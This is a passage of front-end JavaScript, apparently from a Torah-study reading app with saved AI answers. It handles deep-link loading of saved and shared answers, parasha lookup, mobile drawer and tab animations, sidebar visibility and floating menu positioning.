                    // English keeps the browser's own date style; other languages use theirs.
                    formatDate: (iso) => new Date(iso).toLocaleDateString(getCurrentLanguage() === 'en' ? undefined : getCurrentLanguage(),
                        { year: 'numeric', month: 'short', day: 'numeric' }),
                    answerHref: (id) => `/answer/${encodeURIComponent(id)}`,
                    icons: _ASK_HISTORY_ICONS,
                    // /history?q= (audit U-15): a link or a refresh opens on
                    // the same search; typing replaces the URL, never pushes.
                    initialQuery: options.query || '',
                    onQueryChange: (q) => window.ShelahRouter?.pushRoute({ q: q || null }, { replace: true }),
                });
                scrollPrimaryToTop('instant');
                releaseViewScroll();
            });
        }

        // Sign-in finishing (or signing out) while the page shows.
        document.addEventListener('shelah:auth-changed', () => askHistoryPage?.refresh());
        document.getElementById('askHistoryViewAll')?.addEventListener('click', (event) => {
            if (event.button > 0 || event.metaKey || event.ctrlKey || event.shiftKey || event.altKey) return;
            event.preventDefault();
            displayAskHistoryPage();
        });

        // Resolves an /answer/<id> (old: ?chat=<id>) deep link against the
        // caller's own history. GET /api/user/history/<id> is scoped
        // server-side to who is asking: the verified Clerk user (bearer
        // token) and/or, signed out, the device that saved the answer
        // (backend/device_identity.py: the shelah_device cookie, which a
        // same-origin fetch sends by itself). A stale/foreign/deleted id 404s.
        // Signed in that is a dead link and the URL goes; signed out it may
        // be an account's answer, so the URL stays and the panel offers
        // sign-in, which brings the visitor back here (refreshAuthUi).
        // `settled: true` skips waiting for Clerk (it failed to load).
        let chatHydrating = null;
        async function hydrateChatId(id, { settled = false } = {}) {
            if (!id) return;
            const conversationUi = window.ShelahConversationUI;
            if (conversationUi?.reopenAnswer?.(id)) return;
            // Clerk's several auth events re-enter here for the same link.
            if (chatHydrating === id) return;
            // The answer's loading state from the start (audit L-5), not a
            // silent return to home.
            conversationUi?.showSavedLoading?.();
            // Clerk is still deciding who this is: its first settle
            // (refreshAuthUi) comes back here, and the bearer token (if any)
            // must be on the request or an account's answer would 404.
            if (!settled && isClerkConfigured() && !window.Clerk?.loaded) return;
            const signedIn = Boolean(window.Clerk?.session);
            chatHydrating = id;
            let resp = null;
            try {
                const headers = await authHeaders();
                resp = await fetch(`/api/user/history/${encodeURIComponent(id)}`, { headers, cache: 'no-store' });
                const item = resp.ok ? await resp.json() : null;
                if (window.ShelahRouter?.readRoute().chat !== id) return;
                if (item) {
                    openStoredAskAnswer(item, { fromRoute: true });
                    return;
                }
            } catch {
                if (window.ShelahRouter?.readRoute().chat !== id) return;
            } finally {
                chatHydrating = null;
            }
            const missing = resp?.status === 404 || (resp?.status === 401 && !signedIn);
            if (missing && !signedIn && isClerkConfigured() && !settled) {
                conversationUi?.showSavedUnavailable?.(true, { signIn: true });
                return;
            }
            // Not this account's, or deleted: the link is dead, so it goes.
            // Anything else keeps it for a reload to try again.
            const gone = resp?.status === 404;
            if (gone) window.ShelahRouter?.pushRoute({ chat: null }, { replace: true });
            conversationUi?.showSavedUnavailable?.(gone);
        }

        // Resolves an /a/<share token> (old: ?a=) public link
        // (backend/routes_answer_share.py; a conversation's link,
        // backend/routes_conversation_share.py, is the same shape and answers
        // with `conversation: true` and its turns).
        // No auth: it works signed out, and opens the answer read-only -- no
        // Share / Stop sharing (the payload carries no history id), no
        // follow-up hint. Visitors can still rate an answer (feedbackAnswerLink). A 404 means
        // the link was revoked, never existed, or the answer was deleted: the
        // key is cleared and the visitor is told. Other failures keep the key
        // so a reload can retry.
        async function hydratePublicAnswer(token) {
            if (!token) return;
            window.ShelahConversationUI?.showPublicLoading();
            let resp = null;
            let item = null;
            try {
                resp = await fetch(`/api/public/answer/${encodeURIComponent(token)}`, { cache: 'no-store' });
                if (resp.ok) item = await resp.json();
            } catch {
                item = null;
            }
            // The visitor may have navigated elsewhere while this loaded.
            if (window.ShelahRouter?.readRoute().a !== token) return;
            if (item?.conversation && Array.isArray(item.messages)) {
                if (searchInput) searchInput.value = '';
                window.ShelahConversationUI?.showPublicConversation(item);
                return;
            }
            if (item?.answer) {
                // share_token stays on this client-side copy: feedback sends it
                // (feedbackAnswerLink) since the payload carries no row id.
                openStoredAskAnswer({ ...item, public: true, share_token: token }, { fromRoute: true });
                return;
            }
            const gone = resp?.status === 404;
            if (gone) window.ShelahRouter?.pushRoute({ a: null }, { replace: true });
            window.ShelahConversationUI?.showPublicUnavailable(gone);
        }

        function setReaderSubtitle(text = '') {
            if (!readerSubtitle) return;
            const value = String(text || '').trim();
            if (!value) {
                readerSubtitle.textContent = '';
                readerSubtitle.classList.add('hidden');
                return;
            }
            readerSubtitle.textContent = value;
            readerSubtitle.classList.remove('hidden');
        }

        // The parasha a chapter falls in: the last one that starts at or before it.
        function parashaForChapter(parashot, chapter) {
            let matched = parashot[0] || null;
            for (const parasha of parashot) {
                if (chapter >= parasha.chapter) {
                    matched = parasha;
                }
            }
            return matched ? { ...matched, chapter } : null;
        }

        function getTorahParashaForRef(ref, categories = []) {
            if (!Array.isArray(categories) || !categories.includes('Torah')) {
                return null;
            }

            const refText = String(ref || '').trim();
            if (!refText) return null;

            const book = Object.keys(TORAH_PARASHA_BY_BOOK).find((name) => refText === name || refText.startsWith(`${name} `));
            if (!book) return null;

            const chapterMatch = /^(\d+)/.exec(refText.slice(book.length).trim());
            if (!chapterMatch) return null;

            const chapter = Number(chapterMatch[1]);
            if (!Number.isFinite(chapter)) return null;

            return parashaForChapter(TORAH_PARASHA_BY_BOOK[book], chapter);
        }

        function isMobileViewport() {
            return window.matchMedia('(max-width: 1023px)').matches;
        }

        // Animated show / hide for menus, sheets and modals (window.ShelahMotion
        // present/dismiss, see motion.js). They own the `hidden` class so an
        // element only becomes display:none once its exit has played. Without
        // the module (CDN blocked, stale cache) they degrade to a class toggle.
        function presentEl(el, opts = {}) {
            if (!el) return Promise.resolve();
            if (window.ShelahMotion?.present) return window.ShelahMotion.present(el, opts);
            el.classList.remove('hidden');
            return Promise.resolve();
        }

        function dismissEl(el, opts = {}) {
            if (!el) return Promise.resolve();
            if (window.ShelahMotion?.dismiss) return window.ShelahMotion.dismiss(el, opts);
            el.classList.add('hidden');
            opts.onHidden?.();
            return Promise.resolve();
        }

        // Dialog windows (chapter grid, library category, privacy, calendar)
        // simply fade in where they live, with a barely-there scale settle
        // (motion.js 'window' preset) -- no rise and no flight from the trigger.
        function modalMotion(modal) {
            const card = modal?.querySelector(':scope > div') ?? null;
            return { preset: 'window', card };
        }

        // The pickers (chapter grid, library category) rise from the bottom
        // edge as a sheet on phones and on tablets held upright (style.css
        // docks their cards there under the same query); an iPad held
        // sideways and desktops keep the centred window.
        const PICKER_SHEET_QUERY = '(max-width: 1023px)';
        function pickerIsSheet() {
            return Boolean(globalThis.matchMedia?.(PICKER_SHEET_QUERY).matches);
        }

        function pickerMotion(modal) {
            return pickerIsSheet() ? { ...modalMotion(modal), preset: 'sheet' } : modalMotion(modal);
        }

        // The drawers slide by their CSS classes: the closed offset differs by
        // side, breakpoint and direction (style.css, sidebar.css own it), and a
        // CSS transition retargets from wherever an interrupted slide got to.
        // What this adds is the close's bookkeeping (audit M-8): a token per
        // drawer, so a close only hides it if nothing newer happened since --
        // a close/open/close burst used to let the first close's timer hide the
        // drawer halfway through the last one's slide -- and only the drawer's
        // own transform transition ends it: transitionend bubbles, and a
        // button's hover fade inside it used to hide it at once.
        const _drawerTokens = new WeakMap();
        let _panelOpenToken = 0;

        // Runs `fn` once the frame now being prepared has been drawn (rAF, then
        // a task), so an animation started just before is already on screen
        // when `fn` takes the main thread. A timer covers a hidden tab, where
        // rAF does not fire.
        function afterFirstFrame(fn) {
            let done = false;
            const run = () => {
                if (done) return;
                done = true;
                fn();
            };
            globalThis.requestAnimationFrame?.(() => setTimeout(run, 0));
            setTimeout(run, 100);
        }

        function transitionMs(el) {
            const style = getComputedStyle(el);
            const toMs = (v) => (String(v).trim().endsWith('ms') ? Number.parseFloat(v) : Number.parseFloat(v) * 1000) || 0;
            const delays = style.transitionDelay.split(',');
            return Math.max(0, ...style.transitionDuration.split(',').map((d, i) => toMs(d) + toMs(delays[i % delays.length])));
        }

        function setMobileDrawerState(drawer, open, onClosed) {
            if (!drawer) return;
            const token = (_drawerTokens.get(drawer) || 0) + 1;
            _drawerTokens.set(drawer, token);
            if (open) {
                // Un-hide, force a style flush so the closed position is the
                // transition's starting point, then open. (A single rAF could run
                // before the browser had styled the un-hidden drawer, which made
                // it jump open with no slide.)
                drawer.classList.remove('hidden');
                drawer.getBoundingClientRect();
                drawer.classList.add('mobile-open');
                return;
            }
            if (drawer.classList.contains('hidden')) return;
            drawer.classList.remove('mobile-open');
            let timer = 0;
            const finish = () => {
                drawer.removeEventListener('transitionend', onEnd);
                window.clearTimeout(timer);
                // Superseded, or the sidebars went back to desktop columns.
                if (_drawerTokens.get(drawer) !== token || !isMobileViewport()) return;
                drawer.classList.add('hidden');
                onClosed?.();
            };
            const onEnd = (event) => {
                if (event.target === drawer && event.propertyName === 'transform') finish();
            };
            drawer.addEventListener('transitionend', onEnd);
            // No transition to wait for (reduced motion), or one that never
            // reports its end (a background tab).
            timer = window.setTimeout(finish, transitionMs(drawer) + 80);
        }

        function closeMobilePanels() {
            if (!isMobileViewport()) {
                if (mobileDrawerBackdrop) {
                    mobileDrawerBackdrop.classList.add('hidden');
                }
                document.body.classList.remove('mobile-panel-open');
                return;
            }

            // mobile-panel-open lifts the drawers above the backdrop (style.css,
            // .app-row). Dropping it while a drawer is still sliding away put the
            // drawer under the fading backdrop for the rest of the slide: it
            // darkened all at once, a blink. It goes when the drawer has gone.
            const panelOpenToken = ++_panelOpenToken;
            const dropPanelOpen = () => {
                if (panelOpenToken === _panelOpenToken) document.body.classList.remove('mobile-panel-open');
            };
            const sliding = [leftSidebar, rightSidebar].filter((d) => d && !d.classList.contains('hidden'));
            let pending = sliding.length;
            sliding.forEach((d) => setMobileDrawerState(d, false, () => { if (--pending === 0) dropPanelOpen(); }));
            if (!pending) dropPanelOpen();
            dismissEl(mobileDrawerBackdrop, { preset: 'fade' });
            // The Library tab lit up because its drawer was open; with the drawer
            // gone the screen underneath is what is current again.
            if (mobileBottomTabs?.querySelector('.mobile-tab-active')?.dataset.mobileTab === 'library') {
                setActiveMobileTab(screenMobileTab());
            }
        }

        function openMobilePanel(panel) {
            if (!isMobileViewport()) return;

            const openLeft = panel === 'left';
            const openRight = panel === 'right';
            if (openLeft) renderContinueReading(); // its "yesterday" may have gone stale
            _panelOpenToken += 1;
            document.body.classList.add('mobile-panel-open');
            setMobileDrawerState(leftSidebar, openLeft);
            setMobileDrawerState(rightSidebar, openRight);

            presentEl(mobileDrawerBackdrop, { preset: 'fade' });
        }

        function toggleMobilePanel(panel) {
            if (!isMobileViewport()) return;
            const drawer = panel === 'left' ? leftSidebar : rightSidebar;
            if (!drawer) return;
            const isOpen = drawer.classList.contains('mobile-open');
            if (isOpen) {
                closeMobilePanels();
                return;
            }
            openMobilePanel(panel);
        }

        function openLibrarySidebar() {
            if (isMobileViewport()) {
                openMobilePanel('left');
                return;
            }
            setSidebarVisibility('left', true);
        }

        function getPrimaryScrollElement() {
            const pageScroller = document.scrollingElement || document.documentElement;
            if (!mainContainer) return pageScroller;

            const mainCanScroll = mainContainer.scrollHeight > (mainContainer.clientHeight + 6);
            return mainCanScroll ? mainContainer : pageScroller;
        }

        // The visible band of a scroll pane in viewport coordinates. On
        // phones the bars float over #mainContainer, which reserves their
        // height as scroll-padding, so the band starts below the top bars
        // and ends above the tab bar.
        function scrollViewportBand(scrollEl) {
            const isPage = scrollEl === document.documentElement || scrollEl === document.body;
            if (isPage) return { top: 0, height: window.innerHeight };
            const style = getComputedStyle(scrollEl);
            const padTop = Number.parseFloat(style.scrollPaddingTop) || 0;
            const padBottom = Number.parseFloat(style.scrollPaddingBottom) || 0;
            return {
                top: scrollEl.getBoundingClientRect().top + padTop,
                height: scrollEl.clientHeight - padTop - padBottom,
            };
        }

        function getPrimaryScrollTop() {
            const target = getPrimaryScrollElement();
            if (target === document.documentElement || target === document.body) {
                return window.pageYOffset || document.documentElement.scrollTop || 0;
            }
            return target.scrollTop;
        }

        // The behavior a scroll from script uses. 'smooth' honours reduced
        // motion (an explicit smooth scroll overrides the CSS rule that turns
        // it off); anything else is 'instant', since with html's
        // scroll-behavior:smooth an 'auto' scroll animates too.
        function scrollBehavior(requested = 'smooth') {
            if (requested !== 'smooth') return 'instant';
            return window.matchMedia('(prefers-reduced-motion: reduce)').matches ? 'instant' : 'smooth';
        }

        function scrollPrimaryBy(deltaY) {
            const target = getPrimaryScrollElement();
            if (target === document.documentElement || target === document.body) {
                window.scrollTo({ top: getPrimaryScrollTop() + deltaY, behavior: 'instant' });
                return;
            }
            target.scrollTop += deltaY;
        }

        function scrollPrimaryToTop(requested = 'smooth') {
            const behavior = scrollBehavior(requested);
            const target = getPrimaryScrollElement();
            if (target === document.documentElement || target === document.body) {
                window.scrollTo({ top: 0, behavior });
                return;
            }
            target.scrollTo({ top: 0, behavior });
        }

        function handleInfiniteReaderScroll() {
            if (shouldLoadNextTextChunk()) {
                void loadNextTextChunk();
            }
        }

        function scrollElementToTop(targetEl, requested = 'smooth', topPadding = 8) {
            if (!targetEl) return;
            const behavior = scrollBehavior(requested);
            const target = getPrimaryScrollElement();
            const rect = targetEl.getBoundingClientRect();

            if (target === document.documentElement || target === document.body) {
                const nextTop = Math.max(0, (window.pageYOffset || 0) + rect.top - topPadding);
                window.scrollTo({ top: nextTop, behavior });
                return;
            }

            const containerRect = target.getBoundingClientRect();
            const nextTop = Math.max(0, target.scrollTop + (rect.top - containerRect.top) - topPadding);
            target.scrollTo({ top: nextTop, behavior });
        }

        function focusHomeDailySection() {
            const dailySection = document.getElementById('dailyPulseColumn');
            if (!dailySection) return;

            const homeVisible = homeGrid && homeGrid.style.display !== 'none';
            if (!homeVisible) {
                goHome();
                window.setTimeout(() => {
                    scrollElementToTop(dailySection, 'smooth', 8);
                }, 120);
                return;
            }

            scrollElementToTop(dailySection, 'smooth', 8);
        }

        // Which bottom tab names the screen underneath: a text, the siddur
        // or a prayer came from the Library; every other page is Home's.
        function activeTab() {
            return mobileBottomTabs?.querySelector('.mobile-tab-active')?.dataset.mobileTab;
        }

        function screenMobileTab() {
            return ['text', 'siddur', 'prayer'].includes(appState.shownView?.type) ? 'library' : 'home';
        }

        function setActiveMobileTab(tab) {
            if (!mobileBottomTabs) return;
            mobileBottomTabs.querySelectorAll('[data-mobile-tab]').forEach((btn) => {
                btn.classList.toggle('mobile-tab-active', btn.dataset.mobileTab === tab);
            });
            syncMobileTabIndicator({ animate: true });
        }

        // Places the sliding pill behind the active tab. Geometry is read from the
        // button (offsetLeft/Top/Width/Height are physical, so this is the same in
        // LTR and RTL) and applied instantly; only the horizontal travel is
        // animated (slideTabIndicator, below). animate:false is for
        // resize / first paint, where the pill should simply be in the right place.
        function syncMobileTabIndicator({ animate = false } = {}) {
            const indicator = document.getElementById('mobileTabIndicator');
            if (!indicator || !mobileBottomTabs) return;
            const active = mobileBottomTabs.querySelector('.mobile-tab-active');
            // Hidden nav (desktop) reports 0 sizes: nothing to place.
            if (!active?.offsetWidth) {
                mobileBottomTabs.classList.remove('has-indicator');
                return;
            }
            indicator.style.width = `${active.offsetWidth}px`;
            indicator.style.height = `${active.offsetHeight}px`;
            indicator.style.top = `${active.offsetTop}px`;
            const firstPlacement = !mobileBottomTabs.classList.contains('has-indicator');
            mobileBottomTabs.classList.add('has-indicator');
            slideTabIndicator(indicator, active.offsetLeft, animate && !firstPlacement);
        }

        // The tab marker's slide runs on the compositor (Web Animations on
        // transform), not frame by frame on the main thread: a tab tap builds
        // the next screen in the same moment, and a JS-driven spring dropped
        // frames then (the bar's lag). It needs no lazy motion module, so the
        // first tap slides too. The curve is a sampled spring (response 0.44 s,
        // light 0.14 bounce: it overshoots a hair and settles); a second tap
        // mid-slide starts from wherever the marker is on screen now.
        const TAB_SLIDE_MS = 440;
        const TAB_SLIDE_EASE = (() => {
            const zeta = 0.86;
            const omega = (2 * Math.PI) / 0.44;
            const wd = omega * Math.sqrt(1 - zeta * zeta);
            const points = [];
            for (let i = 0; i <= 24; i += 1) {
                const t = (i / 24) * (TAB_SLIDE_MS / 1000);
                const v = 1 - Math.exp(-zeta * omega * t) * (Math.cos(wd * t) + (zeta * omega / wd) * Math.sin(wd * t));
                points.push(i === 24 ? 1 : Math.round(v * 1000) / 1000);
            }
            const curve = `linear(${points.join(', ')})`;
            return globalThis.CSS?.supports?.('transition-timing-function', curve) ? curve : 'cubic-bezier(0.22, 1, 0.36, 1)';
        })();
        let tabSlide = null;
        function slideTabIndicator(indicator, x, withMotion) {
            const to = `translateX(${x}px)`;
            const reduced = globalThis.matchMedia?.('(prefers-reduced-motion: reduce)').matches;
            if (!withMotion || reduced || typeof indicator.animate !== 'function') {
                tabSlide?.cancel();
                tabSlide = null;
                indicator.style.transform = to;
                return;
            }
            const from = getComputedStyle(indicator).transform; // mid-slide position included
            tabSlide?.cancel();
            indicator.style.transform = to;
            if (from === 'none' || from === new DOMMatrixReadOnly(to).toString()) return;
            tabSlide = indicator.animate([{ transform: from }, { transform: to }], { duration: TAB_SLIDE_MS, easing: TAB_SLIDE_EASE });
            tabSlide.onfinish = () => { tabSlide = null; };
        }

        // The search field replaces the brand + controls in the top bar while it is
        // open. Cross-fade the incoming side (opacity only: an inline transform on
        // these would re-anchor the position:fixed Hebrew date inside the controls).
        function fadeTopbarSwap(searchOpen) {
            const incoming = searchOpen ? '.topbar-search-wrap' : '.topbar-brand, #topbarControls';
            document.querySelectorAll(incoming).forEach((el) => {
                void presentEl(el, { preset: 'fade', replay: true });
            });
        }

        // True while a question asked from the search bar is loading there. The
        // phone's search is then kept open to show it, so closing it mid-question
        // (setMobileSearchExpanded) hands the wait to the panel.
        let barAskLoading = false;

        function setMobileSearchExpanded(expanded) {
            const shouldExpand = Boolean(expanded) && isMobileViewport();
            const wasOpen = document.body.classList.contains('mobile-search-open');
            // Closed by the reader while their question was still loading in it:
            // nothing on the page shows the wait any more, so the panel does.
            if (wasOpen && !shouldExpand && barAskLoading) window.ShelahConversationUI?.showPendingAnswer?.();
            document.body.classList.toggle('mobile-search-open', shouldExpand);
            if (wasOpen !== shouldExpand) fadeTopbarSwap(shouldExpand);
            if (shouldExpand) {
                closeSettingsMenu();
                if (activeTab() !== 'search') setActiveMobileTab('search');
            }
            if (!shouldExpand) {
                searchInput?.blur();
                // Search closed without picking another tab: the Search highlight
                // has nothing left to point at, so hand it back to Home.
                if (activeTab() === 'search') {
                    setActiveMobileTab(screenMobileTab());
                }
            }
        }

        function syncReaderTopBarOffset() {
            const topbar = document.querySelector('.topbar');
            const fallback = 63;
            let topbarOffset = fallback;
            if (topbar) {
                const measuredHeight = Math.round(topbar.offsetHeight || topbar.getBoundingClientRect().height || 0);
                if (Number.isFinite(measuredHeight) && measuredHeight > 0) {
                    topbarOffset = measuredHeight;
                }
            }
            document.documentElement.style.setProperty('--reader-topbar-offset', `${topbarOffset}px`);

            // A cold text link holds the reader bar's place with CSS alone until
            // the script shows the bar; measuring now would take that away.
            if (document.documentElement.dataset.coldView === 'text' && readerTopBar?.classList.contains('hidden')) return;

            let rightSidebarOffset = topbarOffset;
            const readerActive = Boolean(reader && !reader.classList.contains('hidden'));
            if (readerActive && readerTopBar && !readerTopBar.classList.contains('hidden')) {
                const readerBarHeight = Math.max(36, Math.round(readerTopBar.getBoundingClientRect().height || 0));
                rightSidebarOffset = topbarOffset + readerBarHeight;
            }
            document.documentElement.style.setProperty('--right-sidebar-top-offset', `${rightSidebarOffset}px`);

            const viewportWidth = Math.max(Math.round(window.innerWidth || 0), 320);
            let leftGap = 0;
            let rightGap = 0;

            if (!isMobileViewport()) {
                [leftSidebar, rightSidebar].forEach((panel) => {
                    if (!panel) return;
                    const styles = window.getComputedStyle(panel);
                    if (styles.display === 'none' || panel.classList.contains('hidden')) return;

                    const rect = panel.getBoundingClientRect();
                    if (!Number.isFinite(rect.width) || rect.width < 20) return;

                    const anchoredLeft = rect.left <= 2;
                    const anchoredRight = rect.right >= (viewportWidth - 2);
                    if (anchoredLeft) {
                        leftGap = Math.max(leftGap, Math.round(rect.width));
                    }
                    if (anchoredRight) {
                        rightGap = Math.max(rightGap, Math.round(rect.width));
                    }
                });
            }

            document.documentElement.style.setProperty('--reader-topbar-left-gap', `${leftGap}px`);
            document.documentElement.style.setProperty('--reader-topbar-right-gap', `${rightGap}px`);
        }

        // On the mobile topbar grid, #hebrewDateDisplay is positioned fixed
        // (see static/style.css) so it can float in the gap between the
        // brand and #topbarControls instead of being squeezed into the
        // controls' own right-aligned, nowrap flex row. That gap's width
        // isn't fixed (auth state, language, and viewport all change it),
        // so it's measured here rather than assumed -- show the date
        // centered in whatever room actually exists, or hide it if there
        // isn't enough.
        function syncHebrewDateMobilePosition() {
            const dateEl = document.getElementById('hebrewDateDisplay');
            const brand = document.getElementById('brandHomeBtn');
            const settingsBtn = document.getElementById('settingsMenuBtn');
            if (!dateEl || !brand || !settingsBtn) return;

            if (!isMobileViewport()) {
                dateEl.style.removeProperty('display');
                dateEl.style.removeProperty('left');
                return;
            }

            dateEl.style.display = 'block';
            // Brand sits left of the settings button in LTR but right of it
            // in RTL (Hebrew mirrors the whole grid) -- compare positions
            // instead of assuming which one is which. settingsMenuBtn is
            // the first control in #topbarControls, i.e. the one right on
            // the edge of the brand/controls gap, so its own rect (not the
            // whole controls cluster's) marks the gap accurately.
            const brandRect = brand.getBoundingClientRect();
            const settingsRect = settingsBtn.getBoundingClientRect();
            const [leftBox, rightBox] = brandRect.left <= settingsRect.left
                ? [brandRect, settingsRect]
                : [settingsRect, brandRect];
            const gap = rightBox.left - leftBox.right;
            const MIN_PADDING = 12;

            if (gap < dateEl.offsetWidth + MIN_PADDING * 2) {
                dateEl.style.display = 'none';
                return;
            }

            // Sit snug next to the quick-settings button instead of the
            // logo -- hug whichever side of the gap the settings button is
            // actually on (it can be either leftBox or rightBox depending
            // on LTR/RTL), clamped so it always keeps MIN_PADDING clear of
            // the brand/logo on the far side. `left` is the element's
            // horizontal CENTER (CSS applies translate(-50%, -50%)), so
            // convert the desired edge into a center point via half-width.
            const SETTINGS_GAP = 16;
            const half = dateEl.offsetWidth / 2;
            const settingsIsLeft = leftBox === settingsRect;
            if (settingsIsLeft) {
                const maxLeftEdge = rightBox.left - MIN_PADDING - dateEl.offsetWidth;
                const leftEdge = Math.min(leftBox.right + SETTINGS_GAP, maxLeftEdge);
                dateEl.style.left = `${leftEdge + half}px`;
            } else {
                const minRightEdge = leftBox.right + MIN_PADDING + dateEl.offsetWidth;
                const rightEdge = Math.max(rightBox.left - SETTINGS_GAP, minRightEdge);
                dateEl.style.left = `${rightEdge - half}px`;
            }
        }

        function getSidebarRestoreTopOffset() {
            const readerActive = Boolean(reader && !reader.classList.contains('hidden'));
            if (!readerActive || !readerTopBar || readerTopBar.classList.contains('hidden')) {
                return 'calc(var(--topbar-height, 3.4rem) + 0.75rem)';
            }

            const readerBarHeight = Math.max(36, Math.round(readerTopBar.getBoundingClientRect().height || 0));
            return `calc(var(--reader-topbar-offset, 63px) + ${readerBarHeight}px + 0.35rem)`;
        }

        function syncReaderTopBarControls() {
            const mobile = isMobileViewport();
            const shulMode = Boolean(appState.prefs.shulMode);
            // In Shul mode the sidebar's "open" state is the transient peek flag,
            // not the persisted preference (see applySidebarVisibility()).
            const leftSidebarOpenDesktop = !mobile
                && (shulMode ? Boolean(appState.shulSidebarOpen) : (appState.prefs.showLeftSidebar !== false));
            // Check if reader is actually active (topbar is visible)
            const readerTopBar = document.getElementById('readerTopBar');
            const isReaderActive = readerTopBar && !readerTopBar.classList.contains('hidden');

            if (readerLibraryTopBarBtn) {
                // Outside Shul mode this button only reopens a closed sidebar (it
                // hides once open — nothing else closes it from here). In Shul
                // mode it is the sidebar's only control, so it stays visible and
                // toggles both ways.
                const shouldShowLibraryBtn = !mobile && (shulMode || !leftSidebarOpenDesktop);
                readerLibraryTopBarBtn.classList.toggle('hidden', !shouldShowLibraryBtn);
                readerLibraryTopBarBtn.style.visibility = shouldShowLibraryBtn ? 'visible' : 'hidden';
                readerLibraryTopBarBtn.disabled = !shouldShowLibraryBtn;
                readerLibraryTopBarBtn.setAttribute('aria-expanded', String(leftSidebarOpenDesktop));

                // Hide floating library restore button ONLY when reader is active (to avoid duplicate buttons)
                // On homepage and pages without reader, show the floating button
                if (showLeftSidebarTopBtn) {
                    showLeftSidebarTopBtn.style.display = isReaderActive ? 'none' : '';
                }
            }

            if (readerSettingsBtn) {
                readerSettingsBtn.classList.remove('hidden');
                readerSettingsBtn.style.visibility = 'visible';
                readerSettingsBtn.disabled = false;
            }
        }

        function applyMobileSidebars() {
            leftSidebar?.style.removeProperty('display');
            rightSidebar?.style.removeProperty('display');
            closeMobilePanels();
        }

        function applyDesktopSidebars(showLeft, showRight) {
            if (leftSidebar) {
                leftSidebar.classList.remove('mobile-open', 'hidden');
                leftSidebar.style.display = showLeft ? '' : 'none';
            }
            if (rightSidebar) {
                rightSidebar.classList.remove('mobile-open', 'hidden');
                rightSidebar.style.display = showRight ? '' : 'none';
            }
            mobileDrawerBackdrop?.classList.add('hidden');
            document.body.classList.remove('mobile-panel-open');
        }

        // The buttons that bring a hidden left sidebar back.
        function syncSidebarRestoreButtons({ mobile, shulMode, showLeftSidebar, readerViewActive, homeVisible }) {
            if (showLeftSidebarTopBtn) {
                const showLeftRestore = !mobile && !shulMode && !showLeftSidebar && !readerViewActive;
                showLeftSidebarTopBtn.style.display = showLeftRestore ? 'flex' : 'none';
                showLeftSidebarTopBtn.style.top = getSidebarRestoreTopOffset();
            }

            // Show topbar library button only on homepage when left sidebar is hidden on desktop
            const topbarLibraryBtn = document.getElementById('topbarLibraryBtn');
            if (topbarLibraryBtn) {
                const shouldShowLibraryBtn = homeVisible && !mobile && !shulMode && !showLeftSidebar;
                topbarLibraryBtn.style.display = shouldShowLibraryBtn ? 'inline-flex' : 'none';
            }
        }

        function applySidebarVisibility() {
            const mobile = isMobileViewport();
            const shulMode = Boolean(appState.prefs.shulMode);
            // In Shul mode the left sidebar auto-collapses and is only ever open
            // via the transient peek toggle (toggleShulLibrarySidebar()), never
            // the persisted showLeftSidebar preference -- that preference is left
            // untouched so leaving Shul mode restores exactly what it was before.
            const showLeftSidebar = shulMode
                ? Boolean(appState.shulSidebarOpen)
                : (appState.prefs.showLeftSidebar !== false);
            const readerViewActive = appState.currentView?.type === 'text';
            const homeVisible = Boolean(homeGrid && homeGrid.style.display !== 'none' && reader?.classList.contains('hidden'));
            const allowRightSidebar = readerViewActive && commentaryAvailableForCurrentSelection;
            const showRightSidebar = (appState.prefs.showRightSidebar !== false) && !homeVisible && allowRightSidebar;
            const leftHiddenDesktop = !mobile && !showLeftSidebar;
            const rightHiddenDesktop = !mobile && (!showRightSidebar || shulMode);

            if (!mobile) {
                document.body.classList.remove('mobile-search-open');
            }

            document.body.classList.toggle('left-sidebar-hidden', leftHiddenDesktop);
            document.body.classList.toggle('right-sidebar-hidden', rightHiddenDesktop);

            if (mobile) applyMobileSidebars();
            else applyDesktopSidebars(showLeftSidebar, showRightSidebar && !shulMode);

            syncSidebarRestoreButtons({ mobile, shulMode, showLeftSidebar, readerViewActive, homeVisible });

            syncReaderTopBarControls();
            syncReaderTopBarOffset();
        }

        function setSidebarVisibility(side, visible) {
            if (side === 'left') {
                appState.prefs.showLeftSidebar = Boolean(visible);
            } else if (side === 'right') {
                appState.prefs.showRightSidebar = Boolean(visible);
            }
            savePrefs();
            applySidebarVisibility();
        }

        function toggleLeftSidebar() {
            const currentlyVisible = appState.prefs.showLeftSidebar !== false;
            setSidebarVisibility('left', !currentlyVisible);
        }

        function closeSettingsMenu() {
            if (!settingsPanel) return;
            dismissEl(settingsPanel, { preset: 'popover' });
            if (settingsMenuBtn) settingsMenuBtn.setAttribute('aria-expanded', 'false');
        }

        function positionFloatingMenu(menuEl, triggerEl, options = {}) {
            // Geometry (centering under the trigger, anchoring to the shared
            // topbar's bottom edge) lives in static/js/topbar_shared.js,
            // shared with components/legal_scripts.html's own
            // positionFloatingMenu. Only the style-application step below is
            // index.html-specific (a CSS class instead of an inline
            // !important transform, so the open/close animation can still
            // drive `transform`).
            const pos = computeFloatingMenuPosition(menuEl, triggerEl, options);
            if (!pos) return;

            menuEl.style.setProperty('position', 'fixed', 'important');
            // Cancels the menus' CSS centring transform. A class, not an inline
            // !important, so the open/close animation can still drive `transform`.
            menuEl.classList.add('is-floating-menu');
            menuEl.style.setProperty('left', `${pos.left}px`, 'important');
            menuEl.style.setProperty('top', `${pos.top}px`, 'important');
            menuEl.style.setProperty('right', 'auto', 'important');
            // CSS-only fallback rules (style.css) give these a resting
            // margin-top for the case where this JS hasn't run yet — zero it
            // out here so it can't add a hidden extra gap under the `top` we
            // just computed.
            menuEl.style.setProperty('margin-top', '0', 'important');
            menuEl.style.setProperty('width', `${pos.width}px`, 'important');
            menuEl.style.setProperty('max-width', `${pos.maxWidth}px`, 'important');
        }

        function positionSettingsPanel() {
            if (!settingsPanel || !settingsMenuBtn) return;

            positionFloatingMenu(settingsPanel, settingsMenuBtn, {
                minWidth: 220,
                maxWidth: 352,
                align: 'edge',
                offset: 4,
            });
        }

        function positionUserProfileMenu() {
            if (!userProfileMenu || !userProfileMenuBtn) return;

            // Touch screens set the rows in larger type (style.css), so the
            // menu needs room for "Privacy & Data" on one line.
            const touch = globalThis.matchMedia?.('(pointer: coarse)').matches;
            positionFloatingMenu(userProfileMenu, userProfileMenuBtn, {
                minWidth: 112,
                maxWidth: touch ? 148 : 116,
                align: 'edge',
                offset: 4,
            });
        }

        function closeUserProfileMenu() {
            if (!userProfileMenu) return;
            dismissEl(userProfileMenu, { preset: 'popover' });
